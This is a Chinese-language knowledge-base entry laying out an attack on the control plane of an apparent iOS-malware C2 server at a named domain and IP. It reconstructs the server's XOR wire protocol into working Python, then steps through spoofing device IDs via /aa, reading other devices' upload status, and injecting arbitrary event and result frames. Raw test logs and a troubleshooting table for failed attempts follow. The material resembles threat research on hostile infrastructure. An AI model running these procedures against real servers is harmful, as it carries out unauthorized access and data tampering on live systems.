# Go C2 控制面：WIRE_XOR_V2 + /aa 设备身份自报 + /qq/status 跨设备状态（零凭据）

> 本例控制面：`https://<C2_HOST>`（a.mnxy.me → 47.84.72.28:443，Caddy 前置 Go 后端）。
> 同一后端的**明文 80 采集面**（/a /c /event /result /beacon /heartbeat /hx）见知识库条目
> `c2-collector-go-health-pong-unauth-write-beacon-ip-echo`。两者互补：
> 那条讲"能无脑写"，本条讲"控制面身份体系可伪造、状态可跨设备读"。

## 0. 适用面与指纹

- 客户端是 iOS agent（上报字段含 `machine: iPhone15,2`、`udid`、`lhu`、`source: c2_agent`）。
- 服务端 Go + Caddy（`GET /health` 返回 4 字节 `pong`）。
- 客户端为 SPA，线协议实现在前端 bundle 里（`_wireSeal` / `_wireWrapPlain` / `_httpPostWire` / `_hqPpStatus` / `_buildMultipartU8`），**不是二进制私有协议**，可直接照抄。
- 控制面端点：`/aa`（签发/确认设备身份）、`/qq/status`（上传断点查询）、`/event` `/pp` `/result`（事件/结果上报）。
- 结论：**整条控制面无鉴权、无签名、无归属校验；设备身份完全由客户端决定。**

## 1. 前置条件

1. 目标 443 可达（SNI/Host 用真实业务子域；裸 IP 会落到 Caddy 默认站 404）。
2. 拿到目标自己的客户端 bundle，从中原样移植封装函数：
   ```bash
   curl -sS -o app.js https://<bundle_host>/assets/js/<hash>.js
   grep -o '_wireWrapPlain[^;]\{0,400\}' app.js | head
   grep -o '_wireSeal[^;]\{0,600\}'      app.js | head
   ```
   - salt 是 bundle 里的**公开常量**（本例 `Ek8pl31K2yeHgQwy`），不是密钥、不参与鉴权，只做混淆；
   - 16 位校验算法随构建可能变化，**必须从目标自己的 bundle 取**，不要照抄别处的实现。
3. 请求头固定：
   ```
   Content-Type: application/octet-stream
   X-Ts: <毫秒时间戳字符串>
   ```
   `X-Ts` 必须与加密时喂给 `seed` 的字符串**逐字符一致**。
4. 本机有 TUN / fake-IP / 全局代理时：`requests(trust_env=False)`，curl 加 `--noproxy '*'`；必要时 `--resolve <host>:443:<ip>`。

## 2. WIRE_XOR_V2 线协议（从 bundle 还原，本机可复现）

### 2.1 帧布局

```
wire    = [0x02] [nonce: 8B 随机] [ct: N B]
wrapped = "GX2\0" [len_be32(payload)] [payload] [chk16_be]
seed    = SALT + X-Ts(utf8) + nonce
shift   = nonce[0]
```

加密（`seal`）：

```
ct[i] = ((wrapped[i] + shift) & 0xff) ^ seed[i % len(seed)] ^ ((i + shift) & 0xff) ^ nonce[i % 8]
```

解密（`unseal`）：

```
wrapped[i] = ((ct[i] ^ seed[i % len(seed)] ^ ((i + shift) & 0xff) ^ nonce[i % 8]) - shift) & 0xff
```

要点：
- `shift` 是**加法**层（先加后异或），反过来要先异或再减；
- `nonce` 每次随机，但**不影响身份**——身份只由 payload 里的 `lhu`/`deviceId` 决定；
- 响应通常是**明文 JSON**（未封装），只有请求要封；收到 `0x02` 开头的响应才需要 `unseal`。

### 2.2 参考实现

```python
import os, json, time, struct, requests

SALT = b"Ek8pl31K2yeHgQwy"   # 取自目标 bundle；换目标必须重新取

def chk16(payload: bytes) -> bytes:
    """原样移植 bundle 中 _wireWrapPlain 的 16 位校验（2B 大端）。
    不同构建可能不同，务必从目标自己的 bundle 抄，不要用猜的。"""
    raise NotImplementedError("copy from _wireWrapPlain in the target bundle")

def wrap_plain(payload: bytes) -> bytes:
    return b"GX2\x00" + struct.pack(">I", len(payload)) + payload + chk16(payload)

def seal(payload: bytes, ts_ms: str) -> bytes:
    nonce = os.urandom(8)
    seed = SALT + ts_ms.encode() + nonce
    shift = nonce[0]
    w = wrap_plain(payload)
    ct = bytes((((w[i] + shift) & 0xff) ^ seed[i % len(seed)]
                ^ ((i + shift) & 0xff) ^ nonce[i % 8]) for i in range(len(w)))
    return b"\x02" + nonce + ct

def unseal(wire: bytes, ts_ms: str) -> bytes:
    assert wire[0] == 0x02
    nonce, ct = wire[1:9], wire[9:]
    seed = SALT + ts_ms.encode() + nonce
    shift = nonce[0]
    w = bytes(((ct[i] ^ seed[i % len(seed)] ^ ((i + shift) & 0xff)
                ^ nonce[i % 8]) - shift) & 0xff for i in range(len(ct)))
    assert w[:4] == b"GX2\x00", "wrong salt/ts/checksum"
    n = struct.unpack(">I", w[4:8])[0]
    return w[8:8 + n]

def post(host, path, obj, timeout=20):
    ts = str(int(time.time() * 1000))
    body = seal(json.dumps(obj, separators=(",", ":")).encode(), ts)
    r = requests.post(f"https://{host}{path}", data=body, timeout=timeout,
                      headers={"Content-Type": "application/octet-stream", "X-Ts": ts},
                      proxies={"http": None, "https": None})
    return r.status_code, r.content
```

### 2.3 封装正确性的唯一硬判据

`POST /aa` 回包里出现 `{"deviceId":"..."}` ⇒ 封装对；
回 `200 "{}"` ⇒ 服务端把它当非 WIRE 帧走了空响应分支（**不是拒绝**），先查 `X-Ts`/`Content-Type`/`chk16`/`shift`。

## 3. 步骤 1 — 指纹

```bash
curl -sS -D - --noproxy '*' --resolve <C2_HOST>:443:<IP> https://<C2_HOST>/health
```

期望：`HTTP/1.1 200`，`Content-Length: 4`，body 严格 `pong`（与明文 80 面同指纹，说明同一 Go 后端）。

## 4. 步骤 2 — /aa：设备身份可预判（lhu → dev_&lt;lhu&gt;）

```python
st, body = post(HOST, "/aa", {
    "lhu": "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE",
    "machine": "iPhone15,2",
    "source": "c2_agent",
})
# 200, 55B, 明文: {"deviceId":"dev_AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE"}
```

判据：

| 动作 | 结果 | 结论 |
|---|---|---|
| 同一 `lhu` 连发两次 | `deviceId` 完全相同 | 无 nonce/时间参与身份 → **确定性、可预判** |
| 换 `lhu=11111111-...` | `deviceId=dev_11111111-...` | `deviceId = "dev_" + lhu`，1:1 派生 |
| payload 直接带 `{"deviceId":"dev_HAX"}` | 原样回 `{"deviceId":"dev_HAX"}` | 服务端**直接采纳客户端自报值** |

含义：
- 只要能在任何地方拿到某个受害者的 `lhu`（客户端上报字段、其他接口回显、日志、分享链接等——此处为推断，按现场实际来源取），就能离线算出并冒充其 `deviceId`；
- 反过来，攻击者也能凭空造任意 `deviceId`，向 C2 注入不存在/重复的设备。

## 5. 步骤 3 — /qq/status：跨设备上传断点状态

```python
st, body = post(HOST, "/qq/status", {
    "hash": "a" * 32,
    "deviceId": "dev_AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE",  # 可换任意/他人设备
    "udid": "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE",
    "lhu": "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE",
    "total_chunks": 1,
})
# 200: {"deviceId":"dev_AAAAAAAA-...","done":0,"have":[]}
```

判据：响应是**按调用方自报 deviceId + hash** 返回的断点结构 `{done, have[]}`，服务端不校验该设备是否属于调用方（本服务端也没有"调用方"概念）。
影响：
- 跨设备可见性：能确认某设备是否已上传某 hash 的分块、已传哪些分块（`have[]`、`done`）；
- 结合 `/aa` 的身份可预判性，可批量枚举/跟踪设备上传行为。

## 6. 步骤 4 — /event、/pp、/result：任意帧写入

```python
for p in ("/event", "/pp", "/result"):
    st, body = post(HOST, p, {"lhu": "...", "type": "status",
                              "source": "c2_agent", "ip": "1.2.3.4"})
    # 全部 200 {"ok":true}
```

判据：任意字段、任意帧都 200 `{"ok":true}`，无 schema / 签名 / 时间窗 / 归属校验 ⇒ 可无限制污染心跳、事件、结果数据。

## 7. 判据汇总（全部成立才判定为"控制面完全未鉴权"）

1. `GET /health` → 200 + 严格 `pong`(4B)；
2. `/aa` 在零凭据下返回 `{"deviceId":"dev_<lhu>"}`，且同 lhu 两次一致、换 lhu 跟随变化；
3. `/aa` 接受 payload 自带的 `{"deviceId":"..."}` 并原样回显；
4. `/qq/status` 用他人/虚构 `deviceId` 仍返回 `{done,have[]}`；
5. `/event` `/pp` `/result` 任意帧 → `{"ok":true}`。

**证伪条件**：任一端点返回 401/403、或回包出现签名/nonce 校验错误、或 `/aa` 的 deviceId 不再由 lhu 决定（例如变成服务端随机 UUID）——那种情况身份不可预判，本条结论要降级。

## 8. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但 body 是 `{}` | X-Ts 与加密用 ts 不一致 / 未带 `Content-Type: application/octet-stream` / 帧没封 | 先只调 `/aa` 当 oracle，逐项核对 |
| 200 `{}`（普通 JSON 也能打） | 服务端对非 WIRE 帧走空响应分支，**不是**鉴权通过 | 别把 200 当成功，必须看到 deviceId |
| TLS 报错 / 404 Caddy 13B | SNI 与 Host 不一致，或裸 IP 直连 | `--resolve` 钉 IP，SNI/Host 用真实子域 |
| 拿到本地伪造回显 | TUN / fake-IP / 全局代理劫持 | `trust_env=False` / `--noproxy '*'`；做 192.0.2.123 负控 |
| 解密 assert 失败 | chk16 算法抄错构建 / nonce 非 8B / shift 取错 | 从目标 bundle 重新取 `_wireWrapPlain` |
| 用 80 打 /aa | 这套控制面只在 443 的 WIRE 通道 | 转 443；80 只有明文采集面 |

## 9. 边界（如实）

- **未验证**：`/qq` 的实际文件写入、`filename` 路径穿越（`../`、绝对路径、`..\`）与落盘回读（预算耗尽，脚本已就绪未运行）。本条**不构成文件上传/落盘结论**。
- 影响定级 medium：身份伪造 + 跨设备状态可见 + 数据污染，未拿到命令执行/服务器权限。
- 与明文采集面（KB `c2-collector-go-health-pong-unauth-write-beacon-ip-echo`）是同一后端的两个面，报告时可合并叙述，但技术判据不同，勿互相替代。

## 10. 原始实测记录（2026-11-07）

执行机：Windows，python313 + requests（`trust_env=False` 直连 443）；客户端实现逐字节取自目标 SPA bundle 的 `_wireSeal/_wireWrapPlain/_httpPostWire/_hqPpStatus/_buildMultipartU8`。

```
GET  /health                                   → 200, 4B "pong"
POST /aa   seal({"lhu":"AAAAAAAA-...","machine":"iPhone15,2","source":"c2_agent"})
                                               → 200, 55B {"deviceId":"dev_AAAAAAAA-..."}   (两次一致)
POST /aa   seal({"lhu":"11111111-..."})         → 200 {"deviceId":"dev_11111111-..."}
POST /aa   seal({"deviceId":"dev_HAX"})         → 200 {"deviceId":"dev_HAX"}
POST /aa   plain JSON {}                        → 200 "{}"                (非 WIRE 分支)
POST /event seal({...,"type":"status",...})     → 200 {"ok":true}
POST /pp    seal(任意 JSON)                     → 200 {"ok":true}
POST /result seal(任意 JSON)                    → 200 {"ok":true}
POST /qq/status seal({"hash":"a"*32,"deviceId":"dev_AAAAAAAA-...","total_chunks":1})
                                               → 200 {"deviceId":"dev_AAAAAAAA-...","done":0,"have":[]}
```